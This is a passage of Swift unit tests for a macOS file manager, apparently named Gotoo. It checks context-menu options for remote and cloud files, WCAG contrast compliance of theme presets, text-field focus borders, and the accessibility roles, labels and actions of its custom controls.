    func fileContextMenuRemoteAndCloudOpenWithAndEditor() throws {
        let menuBuilder = FileContextMenu()
        var dispatchedAppURLs: [URL] = []
        var dispatchedOtherCount = 0
        var dispatchedEditorCount = 0
        menuBuilder.onAction = { action in
            switch action {
            case .openWithApp(let appURL):
                dispatchedAppURLs.append(appURL)
            case .openWithOther:
                dispatchedOtherCount += 1
            case .openInEditor:
                dispatchedEditorCount += 1
            default:
                break
            }
        }

        let openWithTitle = GotooL10n.text("contextMenu.openWith", defaultValue: "Open With")
        let otherTitle = GotooL10n.text("contextMenu.otherAppEllipsis", defaultValue: "Other…")
        let openInEditorTitle = GotooL10n.text("contextMenu.openInEditor", defaultValue: "Open in Editor")

        // 1. Remote file (with known extension) exposes Open With submenu + Other… + Open in Editor
        let serverID = UUID()
        let remoteDir = RemoteLocationURL.make(serverID: serverID, remotePath: "/srv")
        let remoteFile = FileEntry(
            url: RemoteLocationURL.make(serverID: serverID, remotePath: "/srv/notes.txt"),
            name: "notes.txt",
            isDirectory: false,
            isRemote: true
        )
        let remoteMenu = menuBuilder.buildMenu(
            for: [remoteFile],
            directory: remoteDir,
            hasClipboard: false,
            hasOtherPane: false,
            isRemoteDirectory: true
        )
        let remoteOpenWithItem = try #require(remoteMenu.items.first { $0.title == openWithTitle })
        let remoteOpenWithSub = try #require(remoteOpenWithItem.submenu)
        remoteOpenWithSub.delegate?.menuNeedsUpdate?(remoteOpenWithSub)
        let remoteOtherItem = try #require(remoteOpenWithSub.items.first { $0.title == otherTitle })
        #expect(remoteOtherItem.isEnabled)
        let remoteAppItems = remoteOpenWithSub.items.filter { $0.representedObject is URL }
        #expect(!remoteAppItems.isEmpty)
        if let firstAppItem = remoteAppItems.first, let action = firstAppItem.action {
            _ = menuBuilder.perform(action, with: firstAppItem)
        }
        #expect(dispatchedAppURLs.count == 1)
        if let action = remoteOtherItem.action {
            _ = menuBuilder.perform(action, with: remoteOtherItem)
        }
        #expect(dispatchedOtherCount == 1)

        let remoteEditorItem = try #require(remoteMenu.items.first { $0.title == openInEditorTitle })
        #expect(remoteEditorItem.isEnabled)
        if let action = remoteEditorItem.action {
            _ = menuBuilder.perform(action, with: remoteEditorItem)
        }
        #expect(dispatchedEditorCount == 1)

        // 2. Remote extensionless file falls back cleanly to plainText / installed editors
        let remoteNoExtFile = FileEntry(
            url: RemoteLocationURL.make(serverID: serverID, remotePath: "/srv/README"),
            name: "README",
            isDirectory: false,
            isRemote: true
        )
        let remoteNoExtMenu = menuBuilder.buildMenu(
            for: [remoteNoExtFile],
            directory: remoteDir,
            hasClipboard: false,
            hasOtherPane: false,
            isRemoteDirectory: true
        )
        let noExtOpenWithSub = try #require(remoteNoExtMenu.items.first { $0.title == openWithTitle }?.submenu)
        noExtOpenWithSub.delegate?.menuNeedsUpdate?(noExtOpenWithSub)
        #expect(noExtOpenWithSub.items.contains { $0.representedObject is URL })
        #expect(noExtOpenWithSub.items.contains { $0.title == otherTitle })

        // 3. Remote directory omits Open With and Open in Editor
        let remoteFolder = FileEntry(
            url: RemoteLocationURL.make(serverID: serverID, remotePath: "/srv/sub"),
            name: "sub",
            isDirectory: true,
            isRemote: true
        )
        let remoteFolderMenu = menuBuilder.buildMenu(
            for: [remoteFolder],
            directory: remoteDir,
            hasClipboard: false,
            hasOtherPane: false,
            isRemoteDirectory: true
        )
        #expect(!remoteFolderMenu.items.contains { $0.title == openWithTitle })
        #expect(!remoteFolderMenu.items.contains { $0.title == openInEditorTitle })

        // 4. Cloud file exposes Open With submenu + Open in Editor; cloud directory omits them
        let accountID = UUID()
        let cloudDir = CloudLocationURL.make(provider: .googleDrive, accountID: accountID, remoteID: "root")
        let cloudFile = FileEntry(
            url: CloudLocationURL.make(provider: .googleDrive, accountID: accountID, remoteID: "file-42"),
            name: "spec.md",
            isDirectory: false,
            isRemote: true,
            remoteID: "file-42",
            cloudSyncState: .cloudOnly
        )
        let cloudFileMenu = menuBuilder.buildMenu(
            for: [cloudFile],
            directory: cloudDir,
            hasClipboard: false,
            hasOtherPane: false,
            isCloudDirectory: true
        )
        let cloudOpenWithSub = try #require(cloudFileMenu.items.first { $0.title == openWithTitle }?.submenu)
        cloudOpenWithSub.delegate?.menuNeedsUpdate?(cloudOpenWithSub)
        #expect(cloudOpenWithSub.items.contains { $0.representedObject is URL })
        #expect(cloudOpenWithSub.items.contains { $0.title == otherTitle })
        #expect(cloudFileMenu.items.contains { $0.title == openInEditorTitle })

        let cloudFolder = FileEntry(
            url: CloudLocationURL.make(provider: .googleDrive, accountID: accountID, remoteID: "folder-1"),
            name: "Docs",
            isDirectory: true,
            isRemote: true,
            remoteID: "folder-1"
        )
        let cloudFolderMenu = menuBuilder.buildMenu(
            for: [cloudFolder],
            directory: cloudDir,
            hasClipboard: false,
            hasOtherPane: false,
            isCloudDirectory: true
        )
        #expect(!cloudFolderMenu.items.contains { $0.title == openWithTitle })
        #expect(!cloudFolderMenu.items.contains { $0.title == openInEditorTitle })
    }

    private func srgbLuminance(_ color: NSColor) -> Double {
        let c = color.usingColorSpace(.sRGB) ?? color
        func linearize(_ v: CGFloat) -> Double {
            let d = Double(v)
            return d <= 0.03928 ? d / 12.92 : pow((d + 0.055) / 1.055, 2.4)
        }
        return 0.2126 * linearize(c.redComponent) + 0.7152 * linearize(c.greenComponent) + 0.0722 * linearize(c.blueComponent)
    }

    private func wcagContrastRatio(_ fg: NSColor, over bg: NSColor) -> Double {
        let f = fg.usingColorSpace(.sRGB) ?? fg
        let b = bg.usingColorSpace(.sRGB) ?? bg
        let a = f.alphaComponent
        let composited = NSColor(
            srgbRed: f.redComponent * a + b.redComponent * (1 - a),
            green: f.greenComponent * a + b.greenComponent * (1 - a),
            blue: f.blueComponent * a + b.blueComponent * (1 - a),
            alpha: 1.0
        )
        let l1 = srgbLuminance(composited)
        let l2 = srgbLuminance(b)
        return (max(l1, l2) + 0.05) / (min(l1, l2) + 0.05)
    }

    @MainActor
    @Test("Apple HIG audit: WCAG AA contrast, Increase Contrast, hit targets, VoiceOver & window states")
    func appleHIGAuditCompliance() {
        for preset in ThemePreset.allCases {
            for isDark in [false, true] {
                let theme = ResolvedTheme.resolve(preset: preset, isDark: isDark)
                #expect(!theme.isIncreasedContrast)
                #expect(wcagContrastRatio(theme.inkPrimary, over: theme.canvasBackground) >= 4.5)
                #expect(wcagContrastRatio(theme.inkSecondary, over: theme.canvasBackground) >= 4.5)
                #expect(wcagContrastRatio(theme.inkSecondary, over: theme.sidebarBackground) >= 4.5)
                #expect(wcagContrastRatio(theme.inkTertiary, over: theme.canvasBackground) >= 4.5)
                #expect(wcagContrastRatio(theme.inkTertiary, over: theme.sidebarBackground) >= 4.5)
                #expect(wcagContrastRatio(theme.sidebarSectionTitle, over: theme.sidebarBackground) >= 4.5)
                #expect(wcagContrastRatio(theme.accent, over: theme.canvasBackground) >= 4.5)
                #expect(wcagContrastRatio(theme.accentForeground, over: theme.accent) >= 4.5)
                #expect(wcagContrastRatio(theme.danger, over: theme.canvasBackground) >= 4.5)
                #expect(wcagContrastRatio(theme.success, over: theme.canvasBackground) >= 4.5)
                #expect(wcagContrastRatio(theme.warning, over: theme.canvasBackground) >= 4.5)

                // WCAG 2.2 SC 1.4.11 Non-text Contrast (Increase Contrast mode: hairline ≥ 3.0:1)
                let highContrast = ResolvedTheme.resolve(preset: preset, isDark: isDark, increasedContrast: true)
                #expect(highContrast.isIncreasedContrast)
                let hcSurfaces = [highContrast.canvasBackground, highContrast.surfaceBackground, highContrast.toolbarBackground]
                for surface in hcSurfaces {
                    #expect(wcagContrastRatio(highContrast.hairline, over: surface) >= 3.0)
                }
            }
        }

        let baseClassic = ResolvedTheme.resolve(preset: .classic, isDark: false, increasedContrast: false)
        let highClassic = ResolvedTheme.resolve(preset: .classic, isDark: false, increasedContrast: true)
        #expect(highClassic.isIncreasedContrast)
        #expect(highClassic.hairline.alphaComponent > baseClassic.hairline.alphaComponent)
        #expect(highClassic.strokeStrong.alphaComponent > baseClassic.strokeStrong.alphaComponent)

        let iconBtn = IconToolButton(symbol: "chevron.left", tooltip: "后退 (⌘[)")
        #expect(iconBtn.isAccessibilityElement())
        #expect(iconBtn.accessibilityRole() == .button)
        #expect(iconBtn.accessibilityLabel() == "后退")
        #expect(iconBtn.acceptsFirstResponder)

        let switcher = WorkspaceSwitcherButton(frame: .zero)
        #expect(switcher.isAccessibilityElement())
        #expect(switcher.accessibilityRole() == .popUpButton)
        #expect(switcher.accessibilityLabel()?.isEmpty == false)
        #expect(switcher.acceptsFirstResponder)

        let toggle = GotooToggleSwitch(isOn: true)
        #expect(toggle.isAccessibilityElement())
        #expect(toggle.accessibilityRole() == .checkBox)
        #expect(toggle.accessibilitySubrole() == .switch)
        #expect(toggle.accessibilityValue() as? Int == 1)
        #expect(toggle.acceptsFirstResponder)
        #expect(toggle.intrinsicContentSize.width >= 20 && toggle.intrinsicContentSize.height >= 20)
        #expect(toggle.accessibilityPerformPress())
        #expect(!toggle.isOn)
        #expect(toggle.accessibilityValue() as? Int == 0)
        toggle.isEnabled = false
        #expect(!toggle.accessibilityPerformPress())
        #expect(!toggle.isOn)

        let checkbox = GotooCheckBox(title: "确认", isChecked: false)
        #expect(checkbox.isAccessibilityElement())
        #expect(checkbox.accessibilityRole() == .checkBox)
        #expect(checkbox.accessibilityLabel() == "确认")
        #expect(checkbox.accessibilityValue() as? Int == 0)
        #expect(checkbox.acceptsFirstResponder)
        #expect(checkbox.accessibilityPerformPress())
        #expect(checkbox.isChecked)
        #expect(checkbox.accessibilityValue() as? Int == 1)
        checkbox.isEnabled = false
        #expect(!checkbox.accessibilityPerformPress())
        #expect(checkbox.isChecked)
        let untitledCheckbox = GotooCheckBox()
        #expect(untitledCheckbox.intrinsicContentSize.width >= 20 && untitledCheckbox.intrinsicContentSize.height >= 20)

        let pop = GotooPopUpButton(frame: .zero)
        pop.setItems(["A", "B"], selectedIndex: 0)
        #expect(pop.isAccessibilityElement())
        #expect(pop.accessibilityRole() == .popUpButton)

        let seg = GotooSegmentedPill(titles: ["一", "二"])
        #expect(seg.isAccessibilityElement())
        #expect(seg.accessibilityRole() == .radioGroup)

        let pill = GotooPillButton(title: "打开", style: .neutral)
        #expect(pill.accessibilityLabel() == "打开")

        let prefs = PreferencesWindowController(restoreLastCategory: false)
        prefs.showPage(.general)
        #expect(
            prefs.window?.title
                == String(
                    format: GotooL10n.text("prefs.window.pageTitleFormat", defaultValue: "%@ — Gotoo Settings"),
                    PreferencesPageID.general.title
                )
        )

        let sidebar = SidebarView(frame: NSRect(x: 0, y: 0, width: 224, height: 480))
        let theme = AppState.shared.resolvedTheme
        sidebar.setWindowActive(false)
        #expect(sidebar.layer?.backgroundColor == theme.sidebarBackgroundInactive.cgColor)
        sidebar.setWindowActive(true)
        #expect(sidebar.layer?.backgroundColor == theme.sidebarBackground.cgColor)
    }

    @MainActor
    @Test("Text fields render 1.5pt accent focus borders on editing and clear on blur, dismiss, and reuse")
    func textFieldsRenderAccentFocusBorders() {
        let theme = AppState.shared.resolvedTheme
        let expectedAccentBorder = theme.accent.withAlphaComponent(0.85)
        let expectedHairlineWidth: CGFloat = theme.isIncreasedContrast ? 1.0 : DesignTokens.strokeHairline
        let expectedPaletteUnfocusedWidth: CGFloat = theme.isIncreasedContrast ? 1.0 : 0.5
        let dummyTextView = NSTextView(frame: .zero)

        // 1. TerminalCompletionPopupView & GotooCapsuleSearchField: focus border + command forwarding
        let popup = TerminalCompletionPopupView(frame: NSRect(x: 0, y: 0, width: 340, height: 180))
        let s1 = TerminalCommandSuggestion(
            command: "git status",
            ghostSuffix: "",
            score: 100,
            count: 2,
            lastUsedAt: Date(),
            scopeMatched: true,
            source: .gotoo,
            matchedRanges: []
        )
        let s2 = TerminalCommandSuggestion(
            command: "git diff",
            ghostSuffix: "",
            score: 90,
            count: 1,
            lastUsedAt: Date(),
            scopeMatched: true,
            source: .gotoo,
            matchedRanges: []
        )
        popup.configure(mode: .historySearch, suggestions: [s1, s2], selectedIndex: 0, limitToCurrentScope: true, scopeLabel: "Gotoo")
        #expect(popup.searchField.textField.delegate === popup.searchField)

        popup.searchField.controlTextDidBeginEditing(
            Notification(name: NSControl.textDidBeginEditingNotification, object: popup.searchField.textField)
        )
        #expect(popup.searchField.bgView.borderWidth == 1.5)
        #expect(popup.searchField.bgView.borderColor == expectedAccentBorder)

        #expect(popup.searchField.control(popup.searchField.textField, textView: dummyTextView, doCommandBy: #selector(NSResponder.moveDown(_:))))
        #expect(popup.selectedIndex == 1)
        #expect(popup.searchField.control(popup.searchField.textField, textView: dummyTextView, doCommandBy: #selector(NSResponder.moveUp(_:))))
        #expect(popup.selectedIndex == 0)
        #expect(!popup.searchField.control(popup.searchField.textField, textView: dummyTextView, doCommandBy: #selector(NSResponder.insertTab(_:))))
        #expect(!popup.searchField.control(popup.searchField.textField, textView: dummyTextView, doCommandBy: #selector(NSResponder.insertBacktab(_:))))
        #expect(popup.limitToCurrentScope == true)
        popup.toggleScopeFromKeyboard()
        #expect(popup.limitToCurrentScope == false)

        var dismissedPopup = false
        popup.onDismissRequested = { _ in dismissedPopup = true }
        #expect(popup.searchField.control(popup.searchField.textField, textView: dummyTextView, doCommandBy: #selector(NSResponder.cancelOperation(_:))))
        #expect(dismissedPopup)

        var deletedCommand: String?
        popup.onDeleteSuggestion = { deletedCommand = $0.command }
        popup.searchField.stringValue = ""
        #expect(popup.searchField.control(popup.searchField.textField, textView: dummyTextView, doCommandBy: #selector(NSResponder.deleteBackward(_:))))
        #expect(deletedCommand == "git status")

        popup.searchField.controlTextDidEndEditing(
            Notification(name: NSControl.textDidEndEditingNotification, object: popup.searchField.textField)
        )
        #expect(popup.searchField.bgView.borderWidth == expectedHairlineWidth)

        // 2. CommandPaletteView searchField focus border + dismiss reset
        let palette = CommandPaletteView()
        palette.controlTextDidBeginEditing(
            Notification(name: NSControl.textDidBeginEditingNotification, object: palette.searchField)
        )
        #expect(palette.searchContainer.borderWidth == 1.5)
        #expect(palette.searchContainer.borderColor == expectedAccentBorder)

        palette.controlTextDidEndEditing(
            Notification(name: NSControl.textDidEndEditingNotification, object: palette.searchField)
        )
        #expect(palette.searchContainer.borderWidth == expectedPaletteUnfocusedWidth)

        palette.controlTextDidBeginEditing(
            Notification(name: NSControl.textDidBeginEditingNotification, object: palette.searchField)
        )
        #expect(palette.searchContainer.borderWidth == 1.5)
        palette.dismiss()
        #expect(palette.searchContainer.borderWidth == expectedPaletteUnfocusedWidth)

        // 3. WorkspacePopoverController searchField and nameField focus borders + popover close reset
        let popover = WorkspacePopoverController()
        _ = popover.view
        popover.controlTextDidBeginEditing(
            Notification(name: NSControl.textDidBeginEditingNotification, object: popover.searchField)
        )
        #expect(popover.searchContainer.borderWidth == 1.5)
        #expect(popover.searchContainer.borderColor == expectedAccentBorder)

        popover.controlTextDidEndEditing(
            Notification(name: NSControl.textDidEndEditingNotification, object: popover.searchField)
        )
        #expect(popover.searchContainer.borderWidth == expectedHairlineWidth)

        popover.controlTextDidBeginEditing(
            Notification(name: NSControl.textDidBeginEditingNotification, object: popover.nameField)
        )
        #expect(popover.nameFieldBg.borderWidth == 1.5)
        #expect(popover.nameFieldBg.borderColor == expectedAccentBorder)

        popover.controlTextDidEndEditing(
            Notification(name: NSControl.textDidEndEditingNotification, object: popover.nameField)
        )
        #expect(popover.nameFieldBg.borderWidth == expectedHairlineWidth)

        popover.controlTextDidBeginEditing(
            Notification(name: NSControl.textDidBeginEditingNotification, object: popover.searchField)
        )
        popover.controlTextDidBeginEditing(
            Notification(name: NSControl.textDidBeginEditingNotification, object: popover.nameField)
        )
        popover.closePopover()
        #expect(popover.searchContainer.borderWidth == expectedHairlineWidth)
        #expect(popover.nameFieldBg.borderWidth == expectedHairlineWidth)

        // 4. FileNameCellView inline rename focus border + finishRename + cell reuse cleanup
        let cell = FileNameCellView(frame: NSRect(x: 0, y: 0, width: 240, height: 28))
        let entry = FileEntry(
            url: URL(fileURLWithPath: "/tmp/focus_test.txt"),
            isDirectory: false,
            fileSize: 128,
            modificationDate: Date()
        )
        cell.configure(entry: entry, selected: false, showExtension: true)
        cell.beginRename(entry: entry) { _ in }
        #expect(cell.nameField.wantsLayer == true)
        #expect(cell.nameField.layer?.cornerRadius == 4)
        #expect(cell.nameField.layer?.borderWidth == 1.5)
        #expect(cell.nameField.layer?.borderColor == theme.accent.cgColor)

        #expect(cell.control(cell.nameField, textView: dummyTextView, doCommandBy: #selector(NSResponder.cancelOperation(_:))))
        #expect(cell.nameField.layer?.borderWidth == 0)
        #expect(cell.nameField.layer?.borderColor == nil)

        cell.beginRename(entry: entry) { _ in }
        #expect(cell.nameField.layer?.borderWidth == 1.5)
        cell.configure(entry: entry, selected: false, showExtension: true)
        #expect(cell.nameField.layer?.borderWidth == 0)
        #expect(cell.nameField.layer?.borderColor == nil)
    }

    @MainActor
    @Test("Shared NSAccessibility helpers, proxy elements, and all custom controls expose roles, labels, states, and actions")
    func customControlsAccessibilitySemanticsAndActions() {
        // 1. GotooHoverButton + shared tooltip-label helper
        let hoverBtn = GotooHoverButton(frame: NSRect(x: 0, y: 0, width: 24, height: 24))
        hoverBtn.title = ""
        hoverBtn.toolTip = "刷新列表 (⌘R)"
        #expect(hoverBtn.accessibilityLabel() == "刷新列表")
        #expect(hoverBtn.accessibilityHelp() == "刷新列表 (⌘R)")
        hoverBtn.title = "直接标题"
        #expect(hoverBtn.accessibilityLabel() == "直接标题")

        // 2. GotooSegmentedPill proxy children
        var selectedSegIdx: Int?
        let segPill = GotooSegmentedPill(titles: ["列表", "图标", "分栏"]) { idx in
            selectedSegIdx = idx
        }
        segPill.frame = NSRect(x: 0, y: 0, width: 180, height: 26)
        let segChildren = (segPill.accessibilityChildren() as? [GotooAccessibilityProxyElement]) ?? []
        #expect(segChildren.count == 3)
        #expect(segChildren[0].accessibilityRole() == .radioButton)
        #expect(segChildren[0].accessibilityLabel() == "列表")
        #expect((segChildren[0].accessibilityValue() as? Int) == 1)
        #expect((segChildren[2].accessibilityValue() as? Int) == 0)
        #expect(segChildren[2].accessibilityPerformPress())
        #expect(selectedSegIdx == 2)
        #expect(segPill.selectedIndex == 2)
        #expect((segChildren[2].accessibilityValue() as? Int) == 1)

        // 3. TabBarView proxy children
        let tab1 = WindowTab(customTitle: "工作区一", panes: [PaneState(currentURL: URL(fileURLWithPath: "/tmp"))])
        let tab2 = WindowTab(customTitle: "工作区二", panes: [PaneState(currentURL: URL(fileURLWithPath: "/tmp"))])
        let tabBar = TabBarView(frame: NSRect(x: 0, y: 0, width: 420, height: 32))
        var selectedTabID: UUID?
        var closedTabID: UUID?
        var newTabTriggered = false
        tabBar.onSelectTab = { selectedTabID = $0 }
        tabBar.onCloseTab = { closedTabID = $0 }
        tabBar.onNewTab = { newTabTriggered = true }
        tabBar.setTabs([tab1, tab2], activeID: tab1.id)
        #expect(tabBar.isAccessibilityElement())
        #expect(tabBar.accessibilityRole() == .tabGroup)
        let tabChildren = (tabBar.accessibilityChildren() as? [GotooAccessibilityProxyElement]) ?? []
        let tabRadios = tabChildren.filter { $0.accessibilityRole() == .radioButton }
        let tabButtons = tabChildren.filter { $0.accessibilityRole() == .button }
        #expect(tabRadios.count == 2)
        #expect(tabRadios[0].accessibilityLabel() == "工作区一")
        #expect((tabRadios[0].accessibilityValue() as? Int) == 1)
        #expect(tabRadios[1].accessibilityPerformPress())
        #expect(selectedTabID == tab2.id)
        let expectedCloseTab2Label = String(
            format: GotooL10n.text("tabBar.a11y.closeTabFormat", defaultValue: "Close Tab: %@"),
            "工作区二"
        )
        let closeTab2Proxy = tabButtons.first { $0.accessibilityLabel() == expectedCloseTab2Label }
        #expect(closeTab2Proxy != nil)
        #expect(closeTab2Proxy?.accessibilityPerformPress() == true)
        #expect(closedTabID == tab2.id)
        let expectedNewTabLabel = GotooL10n.text("tabBar.a11y.newTab", defaultValue: "New Tab")
        let plusProxy = tabButtons.first { $0.accessibilityLabel() == expectedNewTabLabel }
        #expect(plusProxy?.accessibilityPerformPress() == true)
        #expect(newTabTriggered)

        // 4. TerminalTabChipView proxy children
        let termItem = TerminalSessionTabItem(id: UUID(), title: "zsh", symbolName: "terminal", isRunning: true, isRemote: false)
        let termChip = TerminalTabChipView(item: termItem, isActive: true, canClose: true, typographyTier: .standard)
        termChip.frame = NSRect(x: 0, y: 0, width: 120, height: 22)
        var selectedSessionID: UUID?
        var closedSessionID: UUID?
        termChip.onSelect = { selectedSessionID = $0 }
        termChip.onClose = { closedSessionID = $0 }
        #expect(termChip.isAccessibilityElement())
        #expect(termChip.accessibilityRole() == .group)
        let chipChildren = (termChip.accessibilityChildren() as? [GotooAccessibilityProxyElement]) ?? []
        #expect(chipChildren.count == 2)
        #expect(chipChildren[0].accessibilityRole() == .radioButton)
        #expect(chipChildren[0].accessibilityLabel() == "zsh")
        #expect((chipChildren[0].accessibilityValue() as? Int) == 1)
        #expect(chipChildren[0].accessibilityPerformPress())
        #expect(selectedSessionID == termItem.id)
        #expect(chipChildren[1].accessibilityRole() == .button)
        #expect(chipChildren[1].accessibilityPerformPress())
        #expect(closedSessionID == termItem.id)

        // 5. CompletionSuggestionListView proxy children
        let suggestionList = CompletionSuggestionListView(frame: NSRect(x: 0, y: 0, width: 320, height: 80))
        suggestionList.mode = .historySearch
        suggestionList.suggestions = [
            TerminalCommandSuggestion(
                command: "git status",
                ghostSuffix: "",
                score: 1.0,
                count: 3,
                lastUsedAt: Date(),
                scopeMatched: true,
                source: .gotoo,
                matchedRanges: []
            ),
            TerminalCommandSuggestion(
                command: "swift test",
                ghostSuffix: "",
                score: 0.9,
                count: 1,
                lastUsedAt: Date(),
                scopeMatched: false,
                source: .zshHistory,
                matchedRanges: []
            ),
        ]
        suggestionList.selectedIndex = 0
        var selectedSuggestionRow: Int?
        var deletedSuggestionRow: Int?
        suggestionList.onSelectRow = { selectedSuggestionRow = $0 }
        suggestionList.onDeleteRow = { deletedSuggestionRow = $0 }
        #expect(suggestionList.isAccessibilityElement())
        #expect(suggestionList.accessibilityRole() == .list)
        let suggestionChildren = (suggestionList.accessibilityChildren() as? [GotooAccessibilityProxyElement]) ?? []
        let suggestionRows = suggestionChildren.filter { $0.accessibilityRole() == .row }
        let deleteBtns = suggestionChildren.filter { $0.accessibilityRole() == .button }
        #expect(suggestionRows.count == 2)
        #expect(deleteBtns.count == 2)
        #expect((suggestionRows[0].accessibilityValue() as? Int) == 1)
        #expect(suggestionRows[1].accessibilityPerformPress())
        #expect(selectedSuggestionRow == 1)
        #expect(deleteBtns[0].accessibilityPerformPress())
        #expect(deletedSuggestionRow == 0)

        // 6. RelationMapCanvasView & ClusterItemButton
        let focusEntry = FileEntry(url: URL(fileURLWithPath: "/tmp/Focus.swift"), isDirectory: false, fileSize: 128)
        let neighborEntry = FileEntry(url: URL(fileURLWithPath: "/tmp/Neighbor.swift"), isDirectory: false, fileSize: 64)
        let edge = RelationEdge(targetURL: neighborEntry.url, targetName: neighborEntry.name, affinity: 0.85, relationLabel: "同目录")
        let relationCanvas = RelationMapCanvasView(frame: NSRect(x: 0, y: 0, width: 480, height: 320))
        var selectedNodeEntry: FileEntry?
        relationCanvas.onSelectEntry = { selectedNodeEntry = $0 }
        relationCanvas.update(focus: focusEntry, neighbors: [(neighborEntry, edge)])
        #expect(relationCanvas.isAccessibilityElement())
        #expect(relationCanvas.accessibilityRole() == .group)
        let nodeProxies = (relationCanvas.accessibilityChildren() ?? []).compactMap { $0 as? GotooAccessibilityProxyElement }
        #expect(nodeProxies.count == 2)
        #expect(nodeProxies[0].accessibilityLabel()?.contains("Focus.swift") == true)
        #expect(nodeProxies[1].accessibilityLabel()?.contains("Neighbor.swift") == true)
        #expect(nodeProxies[1].accessibilityLabel()?.contains("85%") == true)
        #expect(nodeProxies[1].accessibilityPerformPress())
        #expect(selectedNodeEntry?.url == neighborEntry.url)

        let clusterBtn = ClusterItemButton(frame: NSRect(x: 0, y: 0, width: 140, height: 24))
        clusterBtn.title = "README.md"
        clusterBtn.isRowSelected = true
        #expect(clusterBtn.accessibilityLabel() == "README.md")
        #expect((clusterBtn.accessibilityValue() as? Int) == 1)
        #expect(clusterBtn.isAccessibilitySelected())

        // 7. BottomPanelResizeBar
        let resizeBar = BottomPanelResizeBar(frame: NSRect(x: 0, y: 0, width: 300, height: 8))
        var currentHeight: CGFloat = 236
        var didResetHeight = false
        resizeBar.currentHeightProvider = { currentHeight }
        resizeBar.onAccessibilityStepHeight = { delta in currentHeight += delta }
        resizeBar.onDoubleClick = { didResetHeight = true }
        #expect(resizeBar.isAccessibilityElement())
        #expect(resizeBar.accessibilityRole() == .splitter)
        #expect(resizeBar.accessibilityLabel()?.isEmpty == false)
        #expect((resizeBar.accessibilityValue() as? Int) == 236)
        #expect(resizeBar.accessibilityPerformIncrement())
        #expect(currentHeight > 236)
        #expect(resizeBar.accessibilityPerformDecrement())
        #expect(currentHeight == 236)
        #expect(resizeBar.accessibilityPerformPress())
        #expect(didResetHeight)

        // 8. HoverActionRowView
        var triggeredMenuID: String?
        let menuItem = HoverMenuActionItem(
            id: "sort-name",
            title: "按名称排序",
            symbol: "textformat",
            isToggledOn: true,
            isEnabled: true,
            subtitle: "升序"
        ) {}
        let hoverRow = HoverActionRowView(item: menuItem)
        hoverRow.onTrigger = { triggeredMenuID = $0.id }
        #expect(hoverRow.isAccessibilityElement())
        #expect(hoverRow.accessibilityRole() == .menuItem)
        #expect(hoverRow.accessibilityLabel()?.contains("按名称排序") == true)
        #expect(hoverRow.accessibilityLabel()?.contains("升序") == true)
        #expect(hoverRow.isAccessibilityEnabled())
        #expect((hoverRow.accessibilityValue() as? Int) == 1)
        #expect(hoverRow.accessibilityPerformPress())
        #expect(triggeredMenuID == "sort-name")

        // 9. StashHoverFileRowView & StashStackSummaryView
        let stashItem = StashItem(entry: focusEntry)
        let stashRow = StashHoverFileRowView(
            item: stashItem,
            rowIndex: 0,
            rowWidth: 380,
            expireMinutes: 30,
            now: Date(),
            showSeparator: false
        )
        var revealedEntry: FileEntry?
        stashRow.onReveal = { revealedEntry = $0 }
        #expect(stashRow.isAccessibilityElement())
        #expect(stashRow.accessibilityRole() == .group)
        #expect(stashRow.accessibilityLabel() == "Focus.swift")
        let stashIconViews = stashRow.subviews.compactMap { $0 as? NSImageView }
        #expect(stashIconViews.allSatisfy { !$0.isAccessibilityElement() })
        let stashActionButtons = stashRow.subviews.compactMap { $0 as? GotooPillButton }
        #expect(stashActionButtons.count == 3)
        #expect(stashActionButtons.allSatisfy { $0.accessibilityLabel()?.contains("Focus.swift") == true })
        #expect(stashRow.accessibilityPerformPress())
        #expect(revealedEntry?.url == focusEntry.url)

        let stashSummary = StashStackSummaryView(frame: NSRect(x: 0, y: 0, width: 220, height: 30))
        var summaryClicked = false
        stashSummary.onClick = { _ in summaryClicked = true }
        stashSummary.setItems([stashItem, StashItem(entry: neighborEntry)])
        #expect(stashSummary.isAccessibilityElement())
        #expect(stashSummary.accessibilityRole() == .popUpButton)
        #expect(stashSummary.accessibilityLabel()?.contains("Focus.swift") == true)
        #expect(stashSummary.accessibilityLabel()?.contains("2") == true)
        let closedVal = stashSummary.accessibilityValue() as? String
        stashSummary.isHoverMenuOpen = true
        let openVal = stashSummary.accessibilityValue() as? String
        #expect(closedVal != openVal)
        #expect(stashSummary.accessibilityPerformPress())
        #expect(summaryClicked)

        // 10. PathBarView
        let pathBar = PathBarView(frame: NSRect(x: 0, y: 0, width: 320, height: 28))
        pathBar.setURL(URL(fileURLWithPath: "/tmp"))
        #expect(pathBar.isAccessibilityElement())
        #expect(pathBar.accessibilityRole() == .group)
        #expect(pathBar.accessibilityLabel()?.isEmpty == false)
        #expect(pathBar.accessibilityPerformPress())

        // 11. ThemeSwatchButton
        var pickedPreset: ThemePreset?
        let swatch = ThemeSwatchButton(preset: .nordic, appearanceMode: .dark, isSelected: true) { preset in
            pickedPreset = preset
        }
        #expect(swatch.isAccessibilityElement())
        #expect(swatch.accessibilityRole() == .radioButton)
        #expect(swatch.accessibilityLabel() == ThemePreset.nordic.localizedTitle)
        #expect((swatch.accessibilityValue() as? Int) == 1)
        #expect(swatch.isAccessibilitySelected())
        #expect(swatch.accessibilityPerformPress())
        #expect(pickedPreset == .nordic)

        // 12. PaneView & PaneHeaderBar
        let paneID = UUID()
        let paneView = PaneView(paneID: paneID)
        var activatedPaneID: UUID?
        paneView.onActivated = { activatedPaneID = $0 }
        #expect(paneView.isAccessibilityElement())
        #expect(paneView.accessibilityRole() == .group)
        #expect(paneView.accessibilityLabel()?.isEmpty == false)
        #expect(paneView.accessibilityPerformPress())
        #expect(activatedPaneID == paneID)

        let headerBar = PaneHeaderBar(frame: NSRect(x: 0, y: 0, width: 360, height: 30))
        headerBar.configure(
            url: URL(fileURLWithPath: "/tmp"), canBack: false, canForward: false, isActive: true, isMultiPane: false, isMaximized: false, syncOn: false,
            itemSummary: "3 项", canShowAIOrganize: true)
        headerBar.layoutSubtreeIfNeeded()
        #expect(headerBar.isAccessibilityElement())
        #expect(headerBar.accessibilityRole() == .group)
        #expect(headerBar.accessibilityLabel() == GotooL10n.text("paneHeader.a11y.statusBar", defaultValue: "Pane Status Bar"))
        #expect(headerBar.visibleStatsTextForTesting == "3 项")
        #expect(
            headerBar.aiOrganizeButtonForTesting.accessibilityLabel()?
                .contains(GotooL10n.text("paneHeader.aiOrganize.title", defaultValue: "AI Organize")) == true
        )

        let statusPathBar = StatusBarPathView(frame: NSRect(x: 0, y: 0, width: 360, height: 22))
        statusPathBar.configure(
            with: PanePathDisplayInfo(url: URL(fileURLWithPath: "/tmp"), displayPath: "/tmp", editablePath: "/tmp", locationSymbol: "folder"))
